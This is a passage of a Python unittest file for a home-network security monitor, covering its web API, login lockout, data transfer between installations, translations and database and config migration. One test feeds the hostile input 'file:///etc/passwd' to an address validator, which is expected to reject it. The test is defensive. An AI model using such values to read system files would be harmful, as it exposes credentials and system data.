        self.app.policy.set_device_block(False)  # as after the installation
        self.assertEqual(self.req("/api/block", {"id": 1, "minutes": 5})[0], 409)  # own switch, off by default
        self.assertFalse(self.req("/api/status")[1]["device_blockable"])
        self.assertEqual(self.req("/api/settings", {"values": {"device_block": True}})[0], 200)
        self.assertEqual(self.req("/api/block", {"id": 1, "minutes": 5})[0], 200)
        self.assertEqual(self.req("/api/release", {"all": True})[0], 200)
        self.assertEqual(self.req("/api/settings", {"rules": {"tracker": {"action": "block"}}, "values": {"upload_min_mb": 80}})[0], 200)
        self.assertEqual(self.req("/api/settings", {"values": {"quatsch": 1}})[0], 400)
        self.app.threats.replace(parse("d", "Domains", "domains", ["evil.example"]))
        sim.World(self.app.engine).talk(time.time(), 60, "a.evil.example", 1, 1)
        self.app.engine.flush(time.time() + 10)
        z = self.req("/api/device?id=1&zeitraum=heute")[1]["targets"]
        self.assertEqual([x["threat"] for x in z if "evil" in x["domain"]], ["Domains"])
        v = next(x for x in self.req("/api/alerts?filter=alle")[1]["incidents"] if x["rule"] == "threat")
        inc = self.req(f"/api/incident?id={v['id']}")[1]
        self.assertEqual(inc["remotes"][0]["list"], "Domains")
        self.assertTrue(inc["guidance"][0]["steps"])
        self.assertEqual(inc["alerts"][0]["state"], "open")
        self.assertEqual(inc["title"], v["title"])  # page and list agree
        api, two = self.srv.api, [{"rule": "threat"}, {"rule": "scan"}]
        self.assertNotIn("2", api._title(two[0], two))  # not "2× Known threat"
        self.req("/api/incident", {"id": v["id"], "rating": "harmless"})  # answers the proposal, too
        self.assertEqual(self.req(f"/api/incident?id={v['id']}")[1]["alerts"][0]["state"], "done")
        self.assertEqual(self.req("/api/incident", {"id": v["id"], "note": "war ich", "rating": "harmless"})[0], 200)
        self.assertEqual(self.req(f"/api/incident?id={v['id']}")[1]["note"], "war ich")
        self.assertEqual(self.req("/api/incident", {"id": v["id"], "rating": "quatsch"})[0], 400)
        self.assertEqual(self.req("/api/incident?id=99999")[0], 404)
        a = inc["alerts"][0]
        self.assertEqual(self.req("/api/alert", {"id": a["id"], "action": "exception"})[0], 200)
        self.assertEqual(self.req("/api/settings")[1]["exceptions"], ["evil.example"])
        self.assertEqual(self.req("/api/exception", {"remove": "evil.example"})[0], 200)
        self.assertEqual(self.req("/api/settings")[1]["exceptions"], [])
        self.app.store.set("password", "00$00")  # changing the password ends old logins
        self.assertEqual(self.req("/api/status")[0], 401)

    def test_brute_force(self):
        codes = [self.req("/api/login", {"password": "x"})[0] for _ in range(7)]
        self.assertEqual(codes, [403] * 5 + [429] * 2)


if __name__ == "__main__":
    unittest.main()


OLD_SCHEMA = """
CREATE TABLE IF NOT EXISTS device(
  id INTEGER PRIMARY KEY, key TEXT UNIQUE NOT NULL, mac TEXT, ip4 TEXT, name TEXT, hostname TEXT,
  klasse TEXT DEFAULT 'unbekannt', klasse_manuell INTEGER DEFAULT 0,
  first_seen REAL, last_seen REAL, learn_until REAL,
  streng INTEGER DEFAULT 0, geschuetzt INTEGER DEFAULT 0, stumm INTEGER DEFAULT 0);
CREATE TABLE IF NOT EXISTS addr(ip TEXT PRIMARY KEY, device_id INTEGER, last_seen REAL);
CREATE TABLE IF NOT EXISTS traffic(
  hour INTEGER, device_id INTEGER, up INTEGER DEFAULT 0, down INTEGER DEFAULT 0, conns INTEGER DEFAULT 0,
  PRIMARY KEY(hour, device_id)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS target(
  day INTEGER, device_id INTEGER, host TEXT, up INTEGER DEFAULT 0, down INTEGER DEFAULT 0,
  conns INTEGER DEFAULT 0, dns INTEGER DEFAULT 0, blocked INTEGER DEFAULT 0,
  PRIMARY KEY(day, device_id, host)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS baseline(
  device_id INTEGER, domain TEXT, first_seen REAL, erlaubt INTEGER DEFAULT 1,
  PRIMARY KEY(device_id, domain)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS alert(
  id INTEGER PRIMARY KEY, ts REAL, last_ts REAL, count INTEGER DEFAULT 1, rule TEXT, level TEXT,
  device_id INTEGER, domain TEXT, text TEXT, state TEXT, note TEXT DEFAULT '', mailed INTEGER DEFAULT 0);
CREATE INDEX IF NOT EXISTS alert_ts ON alert(last_ts);
CREATE TABLE IF NOT EXISTS block(
  id INTEGER PRIMARY KEY, created REAL, until REAL, device_id INTEGER, domain TEXT, module TEXT,
  ip TEXT, origin TEXT, reason TEXT, state TEXT, error TEXT DEFAULT '');
CREATE TABLE IF NOT EXISTS insight(
  device_id INTEGER, host TEXT, kind TEXT, value TEXT, first_seen REAL, last_seen REAL, count INTEGER DEFAULT 1,
  PRIMARY KEY(device_id, host, kind, value)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS rhythm(device_id INTEGER, domain TEXT, sekunden REAL, last_seen REAL,
  PRIMARY KEY(device_id, domain)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS verlauf(
  minute INTEGER, device_id INTEGER, host TEXT, remote TEXT, port INTEGER, proto INTEGER, dir TEXT,
  up INTEGER DEFAULT 0, down INTEGER DEFAULT 0, conns INTEGER DEFAULT 0, dns INTEGER DEFAULT 0,
  PRIMARY KEY(device_id, minute, host, remote, port, dir)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS vorfall(id INTEGER PRIMARY KEY, notiz TEXT DEFAULT '', bewertung TEXT DEFAULT 'offen', geaendert REAL);
CREATE TABLE IF NOT EXISTS beleg(device_id INTEGER, indicator TEXT, datei TEXT, pakete INTEGER, geaendert REAL,
  PRIMARY KEY(device_id, indicator)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS abgefangen(day TEXT, device_id INTEGER, domain TEXT, n INTEGER, last REAL,
  PRIMARY KEY(day, device_id, domain)) WITHOUT ROWID;
CREATE TABLE IF NOT EXISTS setting(key TEXT PRIMARY KEY, value TEXT);
CREATE TABLE IF NOT EXISTS audit(ts REAL, who TEXT, text TEXT);
"""


class Moving(unittest.TestCase):
    """Taking over the data of another installation, over HTTP as in real life."""

    def install(self, password, **module):
        from cyberhomeguard.web import Server, hash_password
        cfg = copy.deepcopy(config.DEFAULTS)
        cfg["general"].update(data_dir=tempfile.mkdtemp(), report="off", language="de", update_check=False)
        cfg["web"].update(port=0, listen="127.0.0.1", address="http://old:8090")
        cfg["module"] = module
        app = App(cfg)
        app.restarts = []
        app.restart_hook = lambda: app.restarts.append(1)
        app.store.set("password", hash_password(password))
        srv = Server(app)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        return app, f"http://127.0.0.1:{srv.server_address[1]}"

    def setUp(self):
        with open(os.path.join(tempfile.mkdtemp(), "pw"), "w") as f:
            f.write("box-geheim")
        self.old, self.url = self.install("altes-passwort", fritzbox={"host": "10.0.0.1", "user": "u", "password_file": f.name},
                                          mail={"enabled": False, "server": "m", "from": "a@b", "to": ["x@y", "z@y"]})
        sim.World(self.old.engine).talk(time.time(), 60, "netflix.com", 1, 1)
        self.old.engine.flush(time.time() + 10)
        self.old.store.set("config", {"module.fritzbox.user": "neu"})
        self.old.cfg = config.apply_overlay(self.old.file_cfg, self.old.store.get("config"))
        os.makedirs(self.old.data_dir + "/evidence")
        with open(self.old.data_dir + "/evidence/1.pcap", "w") as f:
            f.write("x")
        self.new, self.new_url = self.install("neues-passwort")

    def fails(self, address, password):
        from cyberhomeguard.transfer import TransferError
        with self.assertRaises(TransferError) as e:
            self.new.transfer.fetch(address, password)
        self.assertEqual([n for n in os.listdir(self.new.data_dir) if n.startswith("transfer")], [])
        return e.exception.key

    def test_takes_over_everything(self):
        from cyberhomeguard import transfer
        self.old.store.set("sessions", {"a": 1})
        self.new.transfer.fetch(self.url, "altes-passwort")
        self.assertTrue(self.old.store.get("moved"))
        self.assertEqual(self.old.restarts, [1])
        self.assertEqual([n for n in os.listdir(self.old.data_dir) if n.startswith("export")], [])
        self.new.store.db.close()
        self.assertTrue(transfer.apply(self.new.data_dir))
        self.assertFalse(transfer.apply(self.new.data_dir))
        app = App(self.new.file_cfg)
        self.assertEqual(app.store.q("SELECT * FROM target"), self.old.store.q("SELECT * FROM target"))
        self.assertTrue(app.store.q("SELECT * FROM target"))
        self.assertEqual(app.store.get("password"), self.old.store.get("password"))
        self.assertIsNone(app.store.get("sessions"))
        self.assertFalse(app.moved)
        box = app.cfg["module"]["fritzbox"]
        self.assertEqual((box["host"], box["user"], box["password"]), ("10.0.0.1", "neu", "box-geheim"))
        self.assertFalse(app.cfg["module"]["mail"]["enabled"])
        self.assertEqual(app.cfg["module"]["mail"]["to"], "x@y, z@y")
        self.assertEqual(app.store.get("config").get("web.address"), None)
        self.assertEqual(os.listdir(app.data_dir + "/evidence"), ["1.pcap"])
        self.assertEqual(os.stat(app.store.path).st_mode & 0o777, 0o600)

    def test_nothing_happens_when_it_fails(self):
        self.assertEqual(self.fails(self.url, "falsch"), "err.transfer_password")
        self.assertEqual(self.fails("http://127.0.0.1:1", "x"), "err.transfer_unreachable")
        self.assertEqual(self.fails(self.new_url, "neues-passwort"), "err.transfer_self")
        with mock.patch("cyberhomeguard.web.__version__", "99.0"):
            self.assertEqual(self.fails(self.url, "altes-passwort"), "err.transfer_newer")
        with mock.patch("cyberhomeguard.transfer.pack", lambda app, path: open(path, "wb").close()):
            with self.assertRaises(Exception):
                self.new.transfer.fetch(self.url, "altes-passwort")
        self.assertFalse(self.old.store.get("moved"))

    def test_old_installation_pauses(self):
        self.old.store.set("moved", True)
        dev = self.old.store.one("SELECT id FROM device")["id"]
        self.old.store.x("INSERT INTO block(created,until,device_id,domain,module,state) VALUES(1,2,?,'x.de','adguard','active')", dev)
        cfg = copy.deepcopy(self.old.file_cfg)
        cfg["module"]["dns"] = {"listen": []}
        app = App(cfg)
        self.assertEqual([m.name for m in app.modules], ["dns"])  # devices may depend on it
        app.policy.tick(time.time())
        self.assertEqual(len(app.policy.active()), 1)  # now the business of the other one

    def test_address(self):
        from cyberhomeguard.transfer import TransferError, base_url
        for given, want in (("192.168.178.5", "http://192.168.178.5:8090"), (" http://pi:81/#x ", "http://pi:81"),
                            ("https://chg.example/", "https://chg.example"), ("[fd00::1]", "http://[fd00::1]:8090")):
            self.assertEqual(base_url(given), want)
        for bad in ("", "file:///etc/passwd", "a b"):
            self.assertRaises(TransferError, base_url, bad)


class Translations(unittest.TestCase):
    """All three languages must have the same keys and the same placeholders."""

    def test_catalogs_match(self):
        import re
        from cyberhomeguard import i18n
        cats = {lang: i18n.catalog(lang) for lang in i18n.LANGS}
        ph = lambda text: sorted(set(re.findall(r"\{(\w+)", text)))
        for lang, cat in cats.items():
            self.assertEqual(set(cat), set(cats["en"]), lang)
            for k, v in cat.items():
                self.assertEqual(ph(v), ph(cats["en"][k]), f"{lang} {k}")
                self.assertTrue(v.strip(), f"{lang} {k} is empty")

    def test_every_key_in_code_exists(self):
        import glob
        import os
        import re
        from cyberhomeguard import i18n, playbook, rules
        cat = i18n.catalog("en")
        root = os.path.dirname(rules.__file__)
        used = set()
        for path in glob.glob(root + "/**/*.py", recursive=True):
            text = open(path, encoding="utf-8").read()
            used |= set(re.findall(r'(?:msg|ref|Error|t\(\w+,|t\(lang,|self\.t)\(\s*"([a-z_]+\.[a-z_.0-9]+)"', text))
            used |= set(re.findall(r'(?:msg|ref|PolicyError|ApiError)\("([a-z_]+\.[a-z_.0-9]+)"', text))
        js = open(root + "/web/app.js", encoding="utf-8").read()
        used |= set(re.findall(r'T\("((?:ui|type|finding|reason|answer|category|ev)\.[a-z_0-9]+)"', js))
        for r in rules.RULES:
            used |= {f"rule.{r}.title", f"rule.{r}.info", f"guide.{r}.meaning", f"guide.{r}.harmless", f"guide.{r}.step1"}
        for sid, fields in config.EDITABLE:  # settings in the web interface
            used |= {f"cfg.section.{sid}", *(f"cfg.{f[0]}" for f in fields), *(f"ui.step_{k}" for k in ("fritzbox", "test", "mail", "done"))}
        for c in playbook.COMMANDS:
            used.add(f"cmd.{c}")
        missing = sorted(k for k in used if k not in cat and not k.endswith(".") and k != "err.key")
        self.assertEqual(missing, [])

    def test_labels_and_formats(self):
        from cyberhomeguard import i18n
        self.assertEqual(i18n.label("~instead|HTTP|TLS", "de"), "HTTP statt TLS")
        self.assertEqual(i18n.label("~connection|~adb", "en"), "Android remote debugging (ADB) connection")
        self.assertEqual(i18n.human_bytes(1234567, "de"), "1,2 MB")
        self.assertEqual(i18n.human_bytes(1234567, "en"), "1.2 MB")
        self.assertEqual(i18n.number(1234567, "pl"), "1\u00a0234\u00a0567")
        stored = i18n.msg("alert.upload", sent=5e8, previous=1e8)
        self.assertEqual(i18n.render(stored, "en"), "Sent 500 MB this hour, previous maximum 100 MB.")
        self.assertIn("500 MB", i18n.render(stored, "pl"))
        self.assertEqual(i18n.render("alter deutscher Text", "en"), "alter deutscher Text")
        self.assertEqual(i18n.t("xx", "rule.threat.title"), "Known threat")

    def test_every_rule_has_guidance_in_every_language(self):
        from cyberhomeguard import playbook, rules
        for lang in ("en", "de", "pl"):
            for r in rules.RULES:
                g = playbook.render(r, {"ip": "1.2.3.4", "port": 1, "lport": 2, "name": "x", "device": "d"}, lang)
                self.assertTrue(g["meaning"] and g["steps"], f"{lang} {r}")
                self.assertFalse(any("{" in s for s in g["steps"]), f"{lang} {r}")


class Migration(unittest.TestCase):
    def old_db(self, path):
        import sqlite3
        db = sqlite3.connect(path)
        db.executescript(OLD_SCHEMA)
        db.execute("ALTER TABLE alert ADD COLUMN details TEXT DEFAULT '{}'")
        db.execute("ALTER TABLE alert ADD COLUMN vorfall INTEGER")
        db.execute("INSERT INTO device(id,key,mac,ip4,hostname,klasse,klasse_manuell,first_seen,last_seen,learn_until,streng,"
                   "geschuetzt,stumm) VALUES(1,'02:00:00:00:01:0a','02:00:00:00:01:0a','192.168.178.10','DiskStation',"
                   "'kamera',1,1,2,3,1,0,1)")
        db.execute("INSERT INTO device(id,key,name,klasse,first_seen,last_seen,learn_until) "
                   "VALUES(2,'v6:unbekannt','IPv6 ohne Zuordnung','unbekannt',1,2,3)")
        db.execute("INSERT INTO target VALUES(20000,1,'eingehend · Port 5001',1,2,3,0,0)")
        db.execute("INSERT INTO baseline VALUES(1,'example.org',1,0)")
        details = json.dumps({"ereignisse": [{"art": "verbindung", "zeit": 5, "richtung": "ein", "sicher": True,
                                              "grund": "Verbindungsaufbau gesehen", "gegenstelle": "45.148.10.122",
                                              "port_aussen": 50000, "port_innen": 5001, "antwort": "angenommen"}],
                              "liste": "Spamhaus DROP"})
        db.execute("INSERT INTO alert(id,ts,last_ts,count,rule,level,device_id,domain,text,state,note,mailed,details,vorfall) "
                   "VALUES(7,1,2,3,'verdaechtige_ip','warnung',1,'Port 5001','Alter Text','neu','',1,?,7)", (details,))
        db.execute("INSERT INTO block VALUES(1,1,NULL,1,NULL,'fritzbox','192.168.178.10','automatisch','Alarm 7','aktiv','')")
        db.execute("INSERT INTO insight VALUES(1,'x.example','schadmuster','Krypto-Mining',1,2,1)")
        db.execute("INSERT INTO rhythm VALUES(1,'x.example',60,2)")
        db.execute("INSERT INTO verlauf VALUES(100,1,'eingehend · Port 5001','45.148.10.122',5001,6,'ein',1,2,1,0)")
        db.execute("INSERT INTO vorfall VALUES(7,'war ich','harmlos',3)")
        db.execute("INSERT INTO beleg VALUES(1,'45.148.10.122','1-abc.pcap',3,4)")
        db.execute("INSERT INTO abgefangen VALUES('2026-12-18',1,'evil.example',4,5)")
        db.execute("INSERT INTO audit VALUES(1,'Oberfläche','Gesperrt: DiskStation (ganzes Gerät)')")
        for k, v in (("modus", "action"), ("passwort", "salt$hash"), ("installiert", 1),
                     ("regeln", {"takt": {"aktiv": False}, "tracker": {"aktion": "sperren", "mail": True}}),
                     ("werte", {"klassen": ["tv", "kamera"], "gesperrte_melden": True, "ziele_max": 99}),
                     ("sitzungen", {"x": 1}), ("ausnahmen", ["a.example"])):
            db.execute("INSERT INTO setting VALUES(?,?)", (k, json.dumps(v)))
        db.commit()
        db.close()

    def test_database(self):
        import os
        from cyberhomeguard import migrate
        from cyberhomeguard.store import Store
        d = tempfile.mkdtemp()
        self.old_db(d + "/old.db")
        self.assertEqual(migrate.convert_db(d + "/old.db", d + "/new.db"), 1)
        with self.assertRaises(FileExistsError):
            migrate.convert_db(d + "/old.db", d + "/new.db")
        s = Store(d + "/new.db")
        dev = s.one("SELECT * FROM device WHERE id=1")
        self.assertEqual((dev["category"], dev["category_manual"], dev["strict"], dev["muted"]), ("camera", 1, 1, 1))
        self.assertEqual(s.one("SELECT key, name, category FROM device WHERE id=2"),
                         {"key": "v6:unknown", "name": "IPv6", "category": "unknown"})
        a = s.one("SELECT * FROM alert")
        self.assertEqual((a["rule"], a["level"], a["state"], a["incident"], a["text"]),
                         ("suspicious_ip", "warning", "new", 7, "Alter Text"))
        ev = json.loads(a["details"])
        self.assertEqual(ev["list"], "Spamhaus DROP")
        self.assertEqual({k: ev["events"][0][k] for k in ("kind", "direction", "reason", "remote", "local_port", "answer")},
                         {"kind": "connection", "direction": "in", "reason": "syn", "remote": "45.148.10.122",
                          "local_port": 5001, "answer": "accepted"})
        self.assertEqual(s.one("SELECT origin, state FROM block"), {"origin": "auto", "state": "active"})
        self.assertEqual(s.one("SELECT kind FROM insight")["kind"], "malware")
        self.assertEqual(s.one("SELECT host, dir FROM history"), {"host": "~inbound|5001", "dir": "in"})
        self.assertEqual(s.one("SELECT host FROM target")["host"], "~inbound|5001")
        self.assertEqual(s.one("SELECT note, rating FROM incident"), {"note": "war ich", "rating": "harmless"})
        self.assertEqual(s.one("SELECT file FROM evidence")["file"], "1-abc.pcap")
        self.assertEqual(s.one("SELECT n FROM blocked_hit")["n"], 4)
        self.assertEqual(s.one("SELECT who FROM audit")["who"], "ui")
        self.assertEqual(s.get("mode"), "action")
        self.assertEqual(s.get("password"), "salt$hash")
        self.assertEqual(s.get("rules"), {"beacon": {"enabled": False}, "tracker": {"action": "block", "mail": True}})
        self.assertEqual(s.get("values"), {"categories": ["tv", "camera"], "report_blocked": True, "max_targets": 99})
        self.assertEqual(s.get("exceptions"), ["a.example"])
        app = make()
        app.store = s
        from cyberhomeguard.web import Api
        api = Api(app)
        api.lang = "en"
        inc = api.get_incident({"id": 7})
        self.assertEqual(inc["alerts"][0]["title"], "Suspicious IP")
        self.assertEqual(inc["rating"], "harmless")
        os.remove(d + "/old.db")

    def test_config(self):
        import os
        from cyberhomeguard import migrate
        d = tempfile.mkdtemp()
        with open(d + "/old.toml", "w") as f:
            f.write(f'[allgemein]\ndaten = "{d}/data"\nbericht = "taeglich"\nlern_tage = 7\n[web]\nadresse = "http://x:8090"\n'
                    '[modul.fritzbox]\nhost = "192.168.178.1"\nbenutzer = "hw"\npasswort = "geheim"\n'
                    'schnittstelle = "1-lan"\npaketlaenge = 1600\n'
                    '[modul.mail]\nserver = "m"\nvon = "a@b"\nan = ["c@d"]\nverschluesselung = "keine"\n'
                    '[modul.bedrohungen]\nnetzbetreiber = false\nthreatfox_schluessel = "k"\n'
                    '[modul.adguard]\nurl = "http://h:3080"\nintervall_s = 5\n')
        with self.assertRaisesRegex(config.ConfigError, "migrate"):
            config.load(d + "/old.toml")
        self.assertEqual(migrate.run(d + "/old.toml", d + "/new.toml", out=lambda *_: None), 0)
        self.assertEqual(oct(os.stat(d + "/new.toml").st_mode & 0o777), "0o640")
        cfg = config.load(d + "/new.toml")
        self.assertEqual((cfg["general"]["report"], cfg["general"]["learn_days"], cfg["general"]["language"]),
                         ("daily", 7, "de"))
        self.assertEqual(cfg["web"]["address"], "http://x:8090")
        fb = cfg["module"]["fritzbox"]
        self.assertEqual((fb["user"], fb["password"], fb["interface"], fb["snaplen"]), ("hw", "geheim", "1-lan", 1600))
        mail = cfg["module"]["mail"]
        self.assertEqual((mail["from"], mail["to"], mail["encryption"]), ("a@b", ["c@d"], "none"))
        self.assertEqual(cfg["module"]["threats"], {"asn": False, "threatfox_key": "k"})
        self.assertEqual(cfg["general"]["data_dir"], d + "/data")
        self.assertEqual(cfg["module"]["adguard"]["interval_s"], 5)
        self.assertEqual(migrate.run(d + "/old.toml", d + "/new.toml", out=lambda *_: None), 1)  # never overwrites
